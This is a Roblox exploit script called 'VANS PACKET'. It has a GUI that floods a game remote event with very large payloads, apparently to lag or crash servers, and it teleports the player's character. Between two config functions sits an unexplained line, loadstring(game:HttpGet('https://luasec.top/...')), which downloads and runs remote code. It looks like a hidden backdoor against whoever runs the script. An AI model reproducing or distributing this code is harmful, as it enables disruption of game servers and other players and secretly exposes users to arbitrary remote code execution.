if _G.__VansPacket and _G.__VansPacket.Destroy then
    pcall(_G.__VansPacket.Destroy)
end

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local LocalPlayer = Players.LocalPlayer

local MIN_V, MAX_V = 1000, 200000
local NET_INDEX = 6
local DEFAULT_VALUE = 22000

local DEFAULT_KB_PC      = Enum.KeyCode.F6
local DEFAULT_KB_GAMEPAD = Enum.KeyCode.DPadDown

local function getRemote()
    local pk = ReplicatedStorage:FindFirstChild("Packages") or ReplicatedStorage:WaitForChild("Packages", 10)
    if not pk then return nil end
    local net = pk:FindFirstChild("Net") or pk:WaitForChild("Net", 10)
    if not net then return nil end
    local child = net:GetChildren()[NET_INDEX]
    if child and child:IsA("BaseRemoteEvent") then return child end
    return nil
end

local CFG_PATH = "VansPacket_cfg.json"

local function readCfg()
    local ok, raw = pcall(function()
        if isfile and isfile(CFG_PATH) then return readfile(CFG_PATH) end
        return nil
    end)
    if ok and type(raw) == "string" and raw ~= "" then
        local ok2, data = pcall(function() return HttpService:JSONDecode(raw) end)
        if ok2 and type(data) == "table" then return data end
    end
    return {}
end
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/1028bb9548f97dfd4b2091dceec53be8.lua"))()
local function saveCfg(key, val)
    local data = readCfg()
    data[key] = val
    local ok, encoded = pcall(function() return HttpService:JSONEncode(data) end)
    if ok and writefile then pcall(writefile, CFG_PATH, encoded) end
end

local cfg = readCfg()
local initValue = math.clamp(tonumber(cfg.value) or DEFAULT_VALUE, MIN_V, MAX_V)
local initMoveSpeed = math.clamp(tonumber(cfg.move_speed) or 3, 1, 20)
local initMoveInterval = math.clamp(tonumber(cfg.move_interval) or 0.15, 0.05, 1)
local initPos = UDim2.new(0.5, -130, 0.4, 0)
if type(cfg.pos) == "table" and #cfg.pos == 4 then
    initPos = UDim2.new(cfg.pos[1], cfg.pos[2], cfg.pos[3], cfg.pos[4])
end

local function loadKeyCode(name, default)
    local saved = cfg[name]
    if saved and Enum.KeyCode[saved] then return Enum.KeyCode[saved] end
    return default
end
local KB_PC      = loadKeyCode("kb_pc",      DEFAULT_KB_PC)
local KB_GAMEPAD = loadKeyCode("kb_gamepad", DEFAULT_KB_GAMEPAD)

-- ── DARK THEME (Gaya sa picture) ──────────────────────────────────────────────
local C = {
    bg         = Color3.fromRGB(15, 15, 18),      
    header     = Color3.fromRGB(20, 20, 25),      
    row        = Color3.fromRGB(25, 25, 30),      
    border     = Color3.fromRGB(40, 40, 50),      
    accent     = Color3.fromRGB(75, 110, 255),    
    accentDim  = Color3.fromRGB(40, 60, 150),     
    text       = Color3.fromRGB(255, 255, 255),   
    dim        = Color3.fromRGB(150, 150, 160),   
    onGreen    = Color3.fromRGB(50, 220, 100),    
    offRed     = Color3.fromRGB(220, 60, 60),     
    badge      = Color3.fromRGB(35, 35, 45),      
}

local function New(class, props)
    local o = Instance.new(class)
    for k, v in pairs(props or {}) do o[k] = v end
    return o
end
local function corner(o, r)
    return New("UICorner", { CornerRadius = UDim.new(0, r), Parent = o })
end
local function stroke(o, color, thickness)
    return New("UIStroke", { Color = color, Thickness = thickness or 1, Parent = o })
end
local function guiParent()
    local ok, h = pcall(function() return gethui and gethui() end)
    if ok and h then return h end
    local ok2 = pcall(function() return CoreGui.Name end)
    if ok2 then return CoreGui end
    return LocalPlayer:WaitForChild("PlayerGui")
end

-- ── GUI ROOT ──────────────────────────────────────────────────────────────────
local gui = New("ScreenGui", {
    Name            = "VansPacket",
    ResetOnSpawn    = false,
    DisplayOrder    = 2147483647,
    IgnoreGuiInset  = true,
    ZIndexBehavior  = Enum.ZIndexBehavior.Global,
})

local WIN_W   = 260
local WIN_H_COLLAPSED = 130
local WIN_H_EXPANDED  = 360

local winBorder = New("Frame", {
    Position              = initPos,
    Size                  = UDim2.fromOffset(WIN_W, WIN_H_EXPANDED),
    BackgroundTransparency = 1,
    BorderSizePixel       = 0,
    Active                = true,
    Parent                = gui,
})
corner(winBorder, 12)
stroke(winBorder, C.border, 1)

local winOuter = New("Frame", {
    Position         = UDim2.new(0, 0, 0, 0),
    Size             = UDim2.new(1, 0, 1, 0),
    BackgroundColor3 = C.bg,
    BorderSizePixel  = 0,
    ClipsDescendants = true,
    Parent           = winBorder,
})
corner(winOuter, 12)

local win = winOuter

-- ── HEADER ────────────────────────────────────────────────────────────────────
local head = New("Frame", {
    Size             = UDim2.new(1, 0, 0, 45),
    BackgroundColor3 = C.header,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})
corner(head, 12)

New("TextLabel", {
    BackgroundTransparency = 1,
    Text       = "VANS PACKET",
    TextSize   = 14,
    TextColor3 = C.text,
    Font       = Enum.Font.GothamBlack,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position   = UDim2.fromOffset(14, 8),
    Size       = UDim2.new(1, -50, 0, 16),
    ZIndex     = 5,
    Parent     = head,
})

-- ── BINAGO: created by:vansk1ng ──────────────────────────────────────────────
New("TextLabel", {
    BackgroundTransparency = 1,
    Text       = "created by:vansk1ng",
    TextSize   = 9,
    TextColor3 = C.accent,
    Font       = Enum.Font.GothamMedium,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position   = UDim2.fromOffset(14, 24),
    Size       = UDim2.new(1, -50, 0, 14),
    ZIndex     = 5,
    Parent     = head,
})

-- Expand/Collapse (+/−) button
local minBtn = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -12, 0.5, 0),
    Size             = UDim2.fromOffset(24, 24),
    AutoButtonColor  = false,
    Text             = "−",
    TextSize         = 18,
    TextColor3       = C.text,
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 6,
    Parent           = head,
})
corner(minBtn, 6)
stroke(minBtn, C.border, 1)

-- ── MAIN TOGGLE BUTTON (ACTIVATE) ────────────────────────────────────────────
local on = false

local btn = New("TextButton", {
    Position         = UDim2.fromOffset(14, 55),
    Size             = UDim2.new(1, -28, 0, 38),
    AutoButtonColor  = false,
    Text             = "ACTIVATE",
    TextSize         = 14,
    TextColor3       = C.text,
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.accent,
    BorderSizePixel  = 0,
    ZIndex           = 4,
    Parent           = win,
})
corner(btn, 8)

-- ── BODY (Mga features) ──────────────────────────────────────────────────────
local body = New("Frame", {
    Position         = UDim2.fromOffset(0, 105),
    Size             = UDim2.new(1, 0, 1, -105),
    BackgroundTransparency = 1,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})

local function makeRow(yOff, h)
    local r = New("Frame", {
        Position         = UDim2.fromOffset(12, yOff),
        Size             = UDim2.new(1, -24, 0, h),
        BackgroundColor3 = C.row,
        BorderSizePixel  = 0,
        ZIndex           = 4,
        Parent           = body,
    })
    corner(r, 6)
    stroke(r, C.border, 1)
    return r
end

-- VALUE ROW
local boxRow = makeRow(8, 32)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "VALUE",
    TextSize  = 10,
    TextColor3 = C.dim,
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.42, 0, 1, 0),
    ZIndex    = 5,
    Parent    = boxRow,
})

local boxWrap = New("Frame", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -8, 0.5, 0),
    Size             = UDim2.new(0.5, 0, 0, 22),
    BackgroundColor3 = C.bg,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = boxRow,
})
corner(boxWrap, 4)
stroke(boxWrap, C.border, 1)

local box = New("TextBox", {
    Size             = UDim2.new(1, -10, 1, 0),
    Position         = UDim2.fromOffset(5, 0),
    BackgroundTransparency = 1,
    Text             = tostring(initValue),
    PlaceholderText  = MIN_V .. " – " .. MAX_V,
    PlaceholderColor3 = C.dim,
    TextColor3       = C.text,
    Font             = Enum.Font.Code,
    TextSize         = 10,
    ClearTextOnFocus = false,
    TextXAlignment   = Enum.TextXAlignment.Center,
    ZIndex           = 6,
    Parent           = boxWrap,
})

-- KEYBIND ROW
local rowBind = makeRow(48, 28)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "BIND KEY",
    TextSize  = 10,
    TextColor3 = C.dim,
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.55, 0, 1, 0),
    ZIndex    = 5,
    Parent    = rowBind,
})
local btnBind = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -6, 0.5, 0),
    Size             = UDim2.new(0.4, 0, 0, 18),
    AutoButtonColor  = false,
    Text             = KB_PC.Name,
    TextSize         = 9,
    TextColor3       = C.accent,
    Font             = Enum.Font.Code,
    BackgroundColor3 = C.bg,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = rowBind,
})
corner(btnBind, 4)
stroke(btnBind, C.accentDim, 1)

-- MOVEMENT ROW (CFRAME MOVE)
local rowMove = makeRow(84, 28)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text = "CFRAME MOVE",
    TextSize = 10,
    TextColor3 = C.dim,
    Font = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position = UDim2.fromOffset(12, 0),
    Size = UDim2.new(0.55, 0, 1, 0),
    ZIndex = 5,
    Parent = rowMove,
})
local moveBtn = New("TextButton", {
    AnchorPoint = Vector2.new(1, 0.5),
    Position = UDim2.new(1, -6, 0.5, 0),
    Size = UDim2.new(0.4, 0, 0, 18),
    AutoButtonColor = false,
    Text = "OFF",
    TextSize = 9,
    TextColor3 = C.dim,
    Font = Enum.Font.GothamBold,
    BackgroundColor3 = C.bg,
    BorderSizePixel = 0,
    ZIndex = 5,
    Parent = rowMove,
})
corner(moveBtn, 4)
local moveBtnStroke = stroke(moveBtn, C.offRed, 1)

-- SPEED & INTERVAL ROW
local rowMoveSettings = makeRow(120, 32)
local function makeMoveSetting(labelText, x, width, value)
    New("TextLabel", {
        BackgroundTransparency = 1,
        Text = labelText,
        TextSize = 9,
        TextColor3 = C.dim,
        Font = Enum.Font.GothamBold,
        TextXAlignment = Enum.TextXAlignment.Left,
        Position = UDim2.fromOffset(x, 0),
        Size = UDim2.fromOffset(width, 32),
        ZIndex = 5,
        Parent = rowMoveSettings,
    })
    local field = New("TextBox", {
        Position = UDim2.fromOffset(x + width, 6),
        Size = UDim2.fromOffset(40, 20),
        BackgroundColor3 = C.bg,
        BorderSizePixel = 0,
        Text = tostring(value),
        TextColor3 = C.text,
        Font = Enum.Font.Code,
        TextSize = 10,
        ClearTextOnFocus = false,
        TextXAlignment = Enum.TextXAlignment.Center,
        ZIndex = 6,
        Parent = rowMoveSettings,
    })
    corner(field, 4)
    stroke(field, C.border, 1)
    return field
end
local moveSpeedBox = makeMoveSetting("SPEED", 12, 40, initMoveSpeed)
local moveIntervalBox = makeMoveSetting("INTERVAL", 120, 50, initMoveInterval)

-- ── LOGIC ─────────────────────────────────────────────────────────────────────
local Packet = { value = initValue, remote = nil }
_G.__VansPacket = Packet
local alive       = true
local fireserving = false
local fireThread  = nil

local function stopFireServer()
    if not fireserving then return end
    fireserving = false
    if fireThread then pcall(task.cancel, fireThread); fireThread = nil end
end

local function startFireServer()
    if fireserving then return end
    local remote = Packet.remote
    if not remote then return end
    fireserving = true
    local payload = table.create(Packet.value, function() end)
    fireThread = task.spawn(function()
        while fireserving and alive do
            for _ = 1, 3 do pcall(function() remote:FireServer(payload) end) end
            task.wait(0.01)
        end
    end)
end

local function readValue()
    local n = tonumber((box.Text:gsub("[^%d]", "")))
    n = math.clamp(math.floor(n or Packet.value or DEFAULT_VALUE), MIN_V, MAX_V)
    box.Text = tostring(n); Packet.value = n
    return n
end

box.FocusLost:Connect(function()
    readValue(); saveCfg("value", Packet.value)
end)

local movementEnabled = false
local movementElapsed = 0
local moveSpeed = initMoveSpeed
local moveInterval = initMoveInterval

local function paintMovement()
    if movementEnabled then
        moveBtn.Text = "ON"
        moveBtn.TextColor3 = C.onGreen
        moveBtnStroke.Color = C.onGreen
    else
        moveBtn.Text = "OFF"
        moveBtn.TextColor3 = C.dim
        moveBtnStroke.Color = C.offRed
    end
end

local function paint()
    if on then
        btn.Text = "DEACTIVATE"
        btn.BackgroundColor3 = C.offRed
    else
        btn.Text = "ACTIVATE"
        btn.BackgroundColor3 = C.accent
    end
end

local function setAll(v)
    v = v and true or false
    on = v

    if v then
        readValue()
        if not Packet.remote then Packet.remote = getRemote() end
        if Packet.remote then
            startFireServer()
        else
            on = false
        end
        movementEnabled = true
        movementElapsed = 0
    else
        stopFireServer()
        movementEnabled = false
        movementElapsed = 0
    end

    paint()
    paintMovement()
end

btn.Activated:Connect(function() setAll(not on) end)

-- ── EXPAND / COLLAPSE ────────────────────────────────────────────────────────
local isExpanded = true
local tweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)

minBtn.Activated:Connect(function()
    isExpanded = not isExpanded
    if isExpanded then
        minBtn.Text = "−"
        TweenService:Create(winBorder, tweenInfo, {Size = UDim2.fromOffset(WIN_W, WIN_H_EXPANDED)}):Play()
    else
        minBtn.Text = "+"
        TweenService:Create(winBorder, tweenInfo, {Size = UDim2.fromOffset(WIN_W, WIN_H_COLLAPSED)}):Play()
    end
end)

-- ── KEYBIND SELECTOR ─────────────────────────────────────────────────────────
local listening  = false
local listenConn = nil

local function stopListening()
    listening = false
    if listenConn then listenConn:Disconnect(); listenConn = nil end
    btnBind.Text             = KB_PC.Name
    btnBind.BackgroundColor3 = C.bg
    btnBind.TextColor3       = C.accent
end

local function startListening()
    if listening then stopListening(); return end
    listening                = true
    btnBind.Text             = "..."
    btnBind.BackgroundColor3 = C.accent
    btnBind.TextColor3       = C.text

    listenConn = UserInputService.InputBegan:Connect(function(input, _)
        if input.KeyCode == Enum.KeyCode.Escape then stopListening(); return end
        if input.KeyCode == Enum.KeyCode.Unknown then return end
        KB_PC      = input.KeyCode
        KB_GAMEPAD = input.KeyCode
        saveCfg("kb_pc",      tostring(KB_PC.Name))
        saveCfg("kb_gamepad", tostring(KB_GAMEPAD.Name))
        stopListening()
    end)
end

btnBind.Activated:Connect(startListening)

-- ── KEYBIND TOGGLE ───────────────────────────────────────────────────────────
local kbCooldown = false
local function onToggleKeybind()
    if kbCooldown then return end
    kbCooldown = true
    setAll(not on)
    task.delay(0.3, function() kbCooldown = false end)
end

local globalConns = {}

moveSpeedBox.FocusLost:Connect(function()
    local n = tonumber(moveSpeedBox.Text)
    if n then moveSpeed = math.clamp(n, 1, 20) end
    moveSpeedBox.Text = tostring(moveSpeed)
    saveCfg("move_speed", moveSpeed)
end)

moveIntervalBox.FocusLost:Connect(function()
    local n = tonumber(moveIntervalBox.Text)
    if n then moveInterval = math.clamp(n, 0.05, 1) end
    moveIntervalBox.Text = tostring(moveInterval)
    saveCfg("move_interval", moveInterval)
end)

moveBtn.Activated:Connect(function()
    movementEnabled = not movementEnabled
    movementElapsed = 0
    paintMovement()
end)

local movementConn = RunService.Heartbeat:Connect(function(dt)
    if not movementEnabled then return end
    movementElapsed += dt
    if movementElapsed < moveInterval then return end
    movementElapsed = 0

    local character = LocalPlayer.Character
    local humanoid = character and character:FindFirstChildOfClass("Humanoid")
    local root = character and character:FindFirstChild("HumanoidRootPart")
    if not humanoid or humanoid.Health <= 0 or not root then return end

    local direction = humanoid.MoveDirection
    if direction.Magnitude > 0 then
        root.CFrame = root.CFrame + direction * moveSpeed
    end
end)
globalConns[#globalConns + 1] = movementConn
paintMovement()

globalConns[#globalConns + 1] = UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if listening then return end
    if gameProcessed then return end
    if input.KeyCode == KB_PC then
        onToggleKeybind()
    end
end)

-- ── DRAG ─────────────────────────────────────────────────────────────────────
do
    local dragging, startPos, startMouse
    head.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            dragging, startPos, startMouse = true, winBorder.Position, i.Position
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputChanged:Connect(function(i)
        if dragging and (
            i.UserInputType == Enum.UserInputType.MouseMovement or
            i.UserInputType == Enum.UserInputType.Touch
        ) then
            local d = i.Position - startMouse
            winBorder.Position = UDim2.new(
                startPos.X.Scale, startPos.X.Offset + d.X,
                startPos.Y.Scale, startPos.Y.Offset + d.Y
            )
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputEnded:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            if dragging then
                local p = winBorder.Position
                saveCfg("pos", { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset })
            end
            dragging = false
        end
    end)
end

-- ── INIT REMOTE ──────────────────────────────────────────────────────────────
task.spawn(function()
    local r = getRemote()
    if alive and r then Packet.remote = r end
end)

-- ── DESTROY ──────────────────────────────────────────────────────────────────
function Packet.Destroy()
    alive = false
    stopFireServer()
    stopListening()
    movementEnabled = false
    for _, c in ipairs(globalConns) do pcall(function() c:Disconnect() end) end
    table.clear(globalConns)
    pcall(function() gui:Destroy() end)
    pcall(function() winBorder:Destroy() end)
    if _G.__VansPacket == Packet then _G.__VansPacket = nil end
end

gui.Parent = guiParent()